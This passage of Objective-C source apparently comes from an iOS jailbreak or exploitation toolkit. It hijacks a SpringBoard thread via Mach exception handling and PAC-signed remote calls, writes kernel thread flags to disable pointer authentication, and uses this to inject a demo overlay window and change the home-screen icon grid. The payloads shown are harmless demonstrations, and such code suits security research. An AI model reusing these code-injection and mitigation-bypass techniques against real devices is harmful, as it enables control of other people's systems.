    /* iPhone19,3 shares the 24A446 x1 kernel and SpringBoard build
     * (Terminus PR #21). */
    KRWDuoRemoteCallTarget duoTarget = KRWDuoRemoteCallCurrentTarget();
    if ((duoTarget == KRWDuoRemoteCallTarget24A446 ||
         duoTarget == KRWDuoRemoteCallTarget24A446ProMax ||
         duoTarget == KRWDuoRemoteCallTarget24A446Phone15 ||
         duoTarget == KRWDuoRemoteCallTarget24A446Phone14Pro) &&
        [phase isEqualToString:@"phase-3-commit"]) {
        if (error) *error = RCError(170,
            @"24A446 final nested run loop is disabled");
        return NO;
    }
    /* Returning the target to its original main-loop state and then setting
     * AST_GUARD races a sleeping iPhone19,4 thread: machine.cpu_data is null
     * while it is off-CPU, so a raw AST store has no deterministic wakeup.
     * Run the target's main loop as a remote call instead. It services UI
     * work for the same 12-second check-in interval, then returns to our PACed
     * 0x401 sentinel and leaves a normal BAD_ACCESS pending for the next call.
     * difftime seeds d0 without requiring an ARM_NEON_STATE64 reply. */
    uint64_t arguments[2] = {seconds, 0};
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, difftimeFn, arguments, 2, NULL, 0,
            NULL, logger, error,
            [phase stringByAppendingString:@"-duration"])) {
        return NO;
    }
    arguments[0] = runLoopMode;
    arguments[1] = 0; /* returnAfterSourceHandled = false */
    uint64_t reason = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, runLoopFn, arguments, 2, NULL, 0,
            &reason, logger, error,
            [phase stringByAppendingString:@"-run-loop"])) {
        return NO;
    }
    RCLog(logger,
        @"RC DUO CALL phase=%@ resumed=1 method=remote-run-loop seconds=%u reason=%llu",
        phase, (unsigned)seconds, reason);
    return YES;
}

static BOOL RCDuoEnableNoPtrauthThreadState(
    uint64_t targetThread, uint64_t originalMachineFlagsWord,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    (void)originalMachineFlagsWord;
    uint64_t current = 0;
    uint64_t desired = 0;
    uint64_t readback = 0;
    BOOL alreadyEnabled = NO;
    for (int attempt = 0; attempt < 4; ++attempt) {
        if (!RCRead64(targetThread + o->thread_machine_flags, &current, error,
                      @"target machine flags current")) {
            return NO;
        }
        desired = current | (uint64_t)RCArmMachineThreadDisableUserJOP;
        alreadyEnabled = desired == current;
        NSError *writeError = nil;
        if (!alreadyEnabled) {
            (void)RCWriteMonotonicMax64(
                targetThread + o->thread_machine_flags, desired, &writeError,
                @"target ARM_MACHINE_THREAD_DISABLE_USER_JOP");
        }
        if (RCRead64(targetThread + o->thread_machine_flags, &readback, error,
                     @"target machine flags readback") &&
            readback == desired) {
            break;
        }
        if (attempt == 3) {
            if (error && !*error) *error = writeError ?: RCError(168,
                [NSString stringWithFormat:
                    @"target no-ptrauth flag readback mismatch: got=0x%016llx expected=0x%016llx",
                    readback, desired]);
            return NO;
        }
    }
    RCLog(logger,
        @"RC DUO STATE_MODE no_ptrauth=1 already=%d machine_word=0x%016llx persistent=target-lifetime",
        alreadyEnabled, readback);
    return YES;
}

static BOOL RCDuoRunOverlay(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t runLoopFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CFRunLoopRunInMode");
    void *runLoopModeSymbol = dlsym(
        RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    uint64_t runLoopMode = runLoopModeSymbol ?
        *(uint64_t *)runLoopModeSymbol : 0;
    /* Terminus PR #22: on the A15 (iPhone14,2) the nested default-mode pause
     * did not refresh SpringBoard's watchdog check-in. Use common mode there
     * so the pauses return at once; the run stays inside the watchdog window
     * through the read session kept open from the first exception. */
    void *runLoopCommonModeSymbol = dlsym(
        RTLD_DEFAULT, "kCFRunLoopCommonModes");
    uint64_t runLoopCommonMode = runLoopCommonModeSymbol ?
        *(uint64_t *)runLoopCommonModeSymbol : 0;
    const BOOL useCommonRunLoopMode =
        KRWDuoRemoteCallCurrentTarget() ==
            KRWDuoRemoteCallTarget24A446H18Phone14 &&
        runLoopCommonMode != 0;
    if (useCommonRunLoopMode) runLoopMode = runLoopCommonMode;
    if (!objcMsgSend || !mallocFn || !memsetFn || !setjmpFn ||
        !difftimeFn || !atofFn || !runLoopFn || !runLoopMode) {
        if (error) *error = RCError(164,
            @"shared-cache call targets were unavailable");
        return NO;
    }
    if (!RCDuoTranslateSharedCacheAddress(
            signer, runLoopMode, NO, &runLoopMode, error,
            useCommonRunLoopMode ? @"kCFRunLoopCommonModes" :
                @"kCFRunLoopDefaultMode")) return NO;
    RCLog(logger, @"RC DUO RUNLOOP mode=%@ address=0x%016llx",
          useCommonRunLoopMode ? @"common" : @"default", runLoopMode);

    uint64_t appClass = RCDuoClass(signer, "UIApplication");
    uint64_t windowClass = RCDuoClass(signer, "UIWindow");
    uint64_t imageClass = RCDuoClass(signer, "UIImage");
    uint64_t imageViewClass = RCDuoClass(signer, "UIImageView");
    uint64_t configurationClass = RCDuoClass(
        signer, "UIImageSymbolConfiguration");
    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t numberClass = RCDuoClass(signer, "NSNumber");
    uint64_t animationClass = RCDuoClass(signer, "CABasicAnimation");
    uint64_t timingClass = RCDuoClass(signer, "CAMediaTimingFunction");
    if (!appClass || !windowClass || !imageClass || !imageViewClass ||
        !stringClass || !numberClass || !animationClass) {
        if (error) *error = RCError(165, @"UIKit class resolution failed");
        return NO;
    }

    void *linearSymbol = dlsym(RTLD_DEFAULT,
                               "kCAMediaTimingFunctionLinear");
    uint64_t linearName = linearSymbol ? *(uint64_t *)linearSymbol : 0;
    if (linearName && !RCDuoTranslateSharedCacheAddress(
            signer, linearName, NO, &linearName, error,
            @"kCAMediaTimingFunctionLinear")) return NO;
    NSString *imagePath = [NSBundle.mainBundle
        pathForResource:@"revealer_squircle" ofType:@"png"];
    if (!imagePath.length) {
        if (error) *error = RCError(166, @"overlay image is missing");
        return NO;
    }

    char table[RCDuoOverlayTableMax] = {0};
    size_t length = 0;
    const char *path = imagePath.fileSystemRepresentation;
    size_t pathLength = strlen(path) + 1;
    if (pathLength >= sizeof(table)) return NO;
    memcpy(table, path, pathLength);
    length = pathLength;
#define RC_DUO_APPEND_TEXT(variable, text) \
    size_t variable = length; \
    memcpy(table + length, text, sizeof(text)); \
    length += sizeof(text)
    RC_DUO_APPEND_TEXT(offsetKeyX, "position.x");
    RC_DUO_APPEND_TEXT(offsetKeyY, "position.y");
    RC_DUO_APPEND_TEXT(offsetKeyBX, "x");
    RC_DUO_APPEND_TEXT(offsetKeyBY, "y");
    RC_DUO_APPEND_TEXT(offsetDurationX, "2.4");
    RC_DUO_APPEND_TEXT(offsetDurationY, "3.2");
    RC_DUO_APPEND_TEXT(offsetStar, "star.fill");
#undef RC_DUO_APPEND_TEXT
    if (length > sizeof(table)) return NO;

    uint64_t result = 0;
    uint64_t arguments[8] = {0};
    if (progress) progress(1);
    arguments[0] = 0x400;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, arguments, 1,
            NULL, 0, &result, logger, error, @"malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) return NO;
    arguments[0] = buffer;
    arguments[1] = 0;
    arguments[2] = 0x400;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, memsetFn, arguments, 3,
            NULL, 0, NULL, logger, error, @"memset")) return NO;
    NSUInteger spills = (length + RCDuoOverlaySpillBytes - 1) /
        RCDuoOverlaySpillBytes;
    for (NSUInteger spill = 0; spill < spills; ++spill) {
        uint64_t data[10] = {0};
        size_t amount = length - spill * RCDuoOverlaySpillBytes;
        if (amount > RCDuoOverlaySpillBytes)
            amount = RCDuoOverlaySpillBytes;
        memcpy(data, table + spill * RCDuoOverlaySpillBytes, amount);
        arguments[0] = buffer + spill * RCDuoOverlaySpillBytes;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, setjmpFn, arguments, 1,
                data, 10, NULL, logger, error, @"setjmp-spill")) return NO;
    }

    uint64_t app = 0, windows = 0, host = 0, scene = 0, window = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, appClass,
            "sharedApplication", 0, 0, 0, 0, 0, &app, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, app,
            "windows", 0, 0, 0, 0, 0, &windows, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, windows,
            "firstObject", 0, 0, 0, 0, 0, &host, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, host,
            "windowScene", 0, 0, 0, 0, 0, &scene, logger, error) || !scene ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, windowClass,
            "alloc", 0, 0, 0, 0, 0, &window, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "initWithWindowScene:", 1, scene, 0, 0, 0, &window, logger,
            error) || !window) return NO;
    arguments[0] = 1000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"window-level") ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setWindowLevel:", 0, 0, 0, 0, 0, NULL, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setUserInteractionEnabled:", 1, 0, 0, 0, 0, NULL, logger,
            error)) return NO;

    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive,
            RCDuoOverlayPhasePauseSeconds, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-1")) return NO;
    if (progress) progress(2);

    uint64_t pathString = 0, image = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer, 0, 0, 0, &pathString,
            logger, error)) return NO;
    if (pathString && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, imageClass,
            "imageWithContentsOfFile:", 1, pathString, 0, 0, 0, &image,
            logger, error)) return NO;
    if (!image) {
        uint64_t star = 0, configuration = 0;
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                stringClass, "stringWithUTF8String:", 1,
                buffer + offsetStar, 0, 0, 0, &star, logger, error)) return NO;
        if (configurationClass) {
            arguments[0] = 100;
            arguments[1] = 0;
            if (!RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, difftimeFn, arguments, 2, NULL, 0, NULL,
                    logger, error, @"symbol-size") ||
                !RCDuoRemoteMessage(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, objcMsgSend, configurationClass,
                    "configurationWithPointSize:", 0, 0, 0, 0, 0,
                    &configuration, logger, error)) return NO;
        }
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                imageClass, configuration ?
                    "systemImageNamed:withConfiguration:" :
                    "systemImageNamed:", configuration ? 2 : 1,
                star, configuration, 0, 0, &image, logger, error)) return NO;
    }
    if (!image) return NO;
    uint64_t cgImage = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, image,
            "CGImage", 0, 0, 0, 0, 0, &cgImage, logger, error)) return NO;
    if (cgImage) {
        arguments[0] = 2;
        arguments[1] = 0;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, difftimeFn, arguments,
                2, NULL, 0, NULL, logger, error, @"image-scale")) return NO;
        uint64_t scaled = 0;
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                imageClass, "imageWithCGImage:scale:orientation:", 2,
                cgImage, 0, 0, 0, &scaled, logger, error)) return NO;
        if (scaled) image = scaled;
    }
    uint64_t imageView = 0, layer = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            imageViewClass, "alloc", 0, 0, 0, 0, 0, &imageView, logger,
            error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, imageView,
            "initWithImage:", 1, image, 0, 0, 0, &imageView, logger,
            error) || !imageView ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "addSubview:", 1, imageView, 0, 0, 0, NULL, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, imageView,
            "layer", 0, 0, 0, 0, 0, &layer, logger, error)) return NO;

    uint64_t keyX = 0, keyY = 0, animationX = 0;
    uint64_t number50 = 0, number325 = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyX, 0, 0, 0,
            &keyX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyY, 0, 0, 0,
            &keyY, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            animationClass, "animationWithKeyPath:", 1, keyX, 0, 0, 0,
            &animationX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 50, 0, 0, 0, &number50, logger, error))
        return NO;
    if (animationX && number50 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX,
            "setFromValue:", 1, number50, 0, 0, 0, NULL, logger, error))
        return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 325, 0, 0, 0, &number325, logger, error))
        return NO;

    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive,
            RCDuoOverlayPhasePauseSeconds, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-2")) return NO;
    if (progress) progress(3);

    if (animationX && number325 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX, "setToValue:",
            1, number325, 0, 0, 0, NULL, logger, error)) return NO;
    arguments[0] = buffer + offsetDurationX;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, atofFn, arguments, 1,
            NULL, 0, NULL, logger, error, @"duration-x") ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setDuration:", 0, 0, 0, 0, 0, NULL,
            logger, error))) return NO;
    arguments[0] = 1000000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"repeat-duration-x") ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setRepeatDuration:", 0, 0, 0, 0, 0,
            NULL, logger, error)) ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setAutoreverses:", 1, 1, 0, 0, 0,
            NULL, logger, error))) return NO;

    uint64_t timing = 0;
    if (timingClass && linearName && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, timingClass,
            "functionWithName:", 1, linearName, 0, 0, 0, &timing, logger,
            error)) return NO;
    if (animationX && timing && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX,
            "setTimingFunction:", 1, timing, 0, 0, 0, NULL, logger,
            error)) return NO;

    /* The remaining phase performs enough exception round trips to exceed
     * SpringBoard's watchdog window on a busy device. Service its main run
     * loop once here while the overlay is still hidden. */
    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, 1, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-3-checkin")) return NO;

    uint64_t keyBX = 0, keyBY = 0, animationY = 0, number617 = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyBX, 0, 0, 0,
            &keyBX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            animationClass, "animationWithKeyPath:", 1, keyY, 0, 0, 0,
            &animationY, logger, error)) return NO;
    if (animationY && number50 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY,
            "setFromValue:", 1, number50, 0, 0, 0, NULL, logger, error))
        return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 617, 0, 0, 0, &number617, logger, error))
        return NO;
    if (animationY && number617 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY, "setToValue:",
            1, number617, 0, 0, 0, NULL, logger, error)) return NO;
    arguments[0] = buffer + offsetDurationY;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, atofFn, arguments, 1,
            NULL, 0, NULL, logger, error, @"duration-y") ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setDuration:", 0, 0, 0, 0, 0, NULL,
            logger, error))) return NO;
    arguments[0] = 1000000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"repeat-duration-y") ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setRepeatDuration:", 0, 0, 0, 0, 0,
            NULL, logger, error)) ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setAutoreverses:", 1, 1, 0, 0, 0,
            NULL, logger, error))) return NO;
    if (animationY && timing && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY,
            "setTimingFunction:", 1, timing, 0, 0, 0, NULL, logger,
            error)) return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyBY, 0, 0, 0,
            &keyBY, logger, error)) return NO;
    if (layer && animationX && keyBX && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, layer,
            "addAnimation:forKey:", 2, animationX, keyBX, 0, 0, NULL,
            logger, error)) return NO;
    if (layer && animationY && keyBY && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, layer,
            "addAnimation:forKey:", 2, animationY, keyBY, 0, 0, NULL,
            logger, error)) return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setHidden:", 1, 0, 0, 0, 0, NULL, logger, error)) return NO;
    /* Do not enter another nested SpringBoard run loop after unhiding the
     * window.  Restore the captured outer main-loop state immediately; that
     * loop performs the normal CoreAnimation commit without keeping the
     * watchdog dependency on this app alive. */
    RCLog(logger,
        @"RC DUO CALL overlay=PASS window=0x%016llx image_view=0x%016llx restore=outer-run-loop",
        window, imageView);
    return YES;
}


/* --- Five-icon home-screen/dock remote-call demo -------------------------
 * The Duo session can dispatch arbitrary target shared-cache functions and
 * Objective-C messages through the parked SpringBoard thread. Unlike the
 * ForceQuit overlay's UIKit classes, SBIconController is SpringBoard-only,
 * so resolve both classes and selectors in the target with target strings.
 */
static BOOL RCDuoRemoteMessageTargetSelector(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t objcMsgSend, uint64_t receiver, uint64_t selector,
    NSUInteger argumentCount,
    uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4,
    uint64_t *result, krw_log_block_t logger, NSError **error,
    NSString *label) {
    uint64_t arguments[6] = {receiver, selector, a1, a2, a3, a4};
    return RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                               exceptionPort, pending, pendingActive,
                               objcMsgSend, arguments, 2 + argumentCount,
                               NULL, 0, result, logger, error, label);
}

static BOOL RCDuoWriteTargetTable(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t targetBuffer, const void *table, size_t length,
    uint64_t setjmpFn, krw_log_block_t logger, NSError **error) {
    if (!targetBuffer || !table || !length || !setjmpFn) return NO;
    NSUInteger spills = (length + RCDuoOverlaySpillBytes - 1) /
        RCDuoOverlaySpillBytes;
    for (NSUInteger spill = 0; spill < spills; ++spill) {
        uint64_t data[10] = {0};
        size_t amount = length - spill * RCDuoOverlaySpillBytes;
        if (amount > RCDuoOverlaySpillBytes) amount = RCDuoOverlaySpillBytes;
        memcpy(data, (const char *)table + spill * RCDuoOverlaySpillBytes,
               amount);
        uint64_t arguments[1] = {
            targetBuffer + spill * RCDuoOverlaySpillBytes,
        };
        if (!RCDuoRemoteDispatch(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                setjmpFn, arguments, 1, data, 10, NULL, logger, error,
                [NSString stringWithFormat:@"five-icon-table-%lu",
                    (unsigned long)spill])) return NO;
    }
    return YES;
}

typedef struct {
    uint64_t model;
    uint64_t iconListModel;
    uint64_t gridSize;
    uint64_t setGridSize;
    uint64_t layout;
    uint64_t layoutConfiguration;
    uint64_t setPortraitColumns;
    uint64_t setNeedsLayout;
} RCDuoFiveIconSels;

static BOOL RCDuoPatchIconListView(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t objcMsgSend, uint64_t listView,
    const RCDuoFiveIconSels *s, uint64_t columns,
    krw_log_block_t logger, NSError **error, NSString *tag) {
    if (!listView) return YES;
    uint64_t model = 0;
    if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, listView, s->model, 0, 0,0,0,0, &model, logger,
            error, [tag stringByAppendingString:@":model"])) return NO;
    if (!model) {
        if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                objcMsgSend, listView, s->iconListModel, 0, 0,0,0,0, &model,
                logger, error,
                [tag stringByAppendingString:@":iconListModel"])) return NO;
    }
    if (model) {
        uint64_t grid = 0;
        if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                objcMsgSend, model, s->gridSize, 0, 0,0,0,0, &grid, logger,
                error, [tag stringByAppendingString:@":gridSize"])) return NO;
        uint64_t newGrid = (grid & UINT64_C(0xffff0000)) |
            (columns & UINT64_C(0xffff));
        if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                objcMsgSend, model, s->setGridSize, 1, newGrid,0,0,0, NULL,
                logger, error,
                [tag stringByAppendingString:@":setGridSize"])) return NO;
        RCLog(logger, @"RC DUO FIVE_ICON %@ grid=0x%llx -> 0x%llx",
              tag, grid, newGrid);
    }
    uint64_t layout = 0;
    if (RCDuoRemoteMessageTargetSelector(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, listView, s->layout, 0, 0,0,0,0, &layout, logger,
            error, [tag stringByAppendingString:@":layout"]) && layout) {
        uint64_t cfg = 0;
        if (RCDuoRemoteMessageTargetSelector(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                objcMsgSend, layout, s->layoutConfiguration, 0, 0,0,0,0,
                &cfg, logger, error,
                [tag stringByAppendingString:@":layoutConfiguration"]) &&
            cfg) {
            if (!RCDuoRemoteMessageTargetSelector(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending, pendingActive,
                    objcMsgSend, cfg, s->setPortraitColumns, 1, columns,0,0,0,
                    NULL, logger, error,
                    [tag stringByAppendingString:@":setNumberOfPortraitColumns"]))
                return NO;
        }
    }
    if (s->setNeedsLayout &&
        !RCDuoRemoteMessageTargetSelector(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, listView, s->setNeedsLayout, 0, 0,0,0,0, NULL,
            logger, error, [tag stringByAppendingString:@":setNeedsLayout"]))
        return NO;
    return YES;
}

static BOOL RCDuoFiveIconCheckin(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t difftimeFn, uint64_t runLoopFn, uint64_t runLoopMode,
    krw_log_block_t logger, NSError **error, NSString *label) {
    /* Let SpringBoard's main run loop service the watchdog check-in between
     * remote-call groups; without this the target main thread stays parked
     * long enough for the WATCHDOG to kill and respring SpringBoard. */
    return RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
        exceptionPort, pending, pendingActive, 4, difftimeFn, runLoopFn,
        runLoopMode, logger, error, label);
}

static BOOL RCDuoRunFiveIconDemo(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                      "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                          "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                     "difftime");
    uint64_t runLoopFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CFRunLoopRunInMode");
    uint64_t objcGetClassFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "objc_getClass");
    uint64_t selRegisterNameFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                           "sel_registerName");
    void *runLoopModeSymbol = dlsym(RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    uint64_t runLoopMode = runLoopModeSymbol ?
        *(uint64_t *)runLoopModeSymbol : 0;
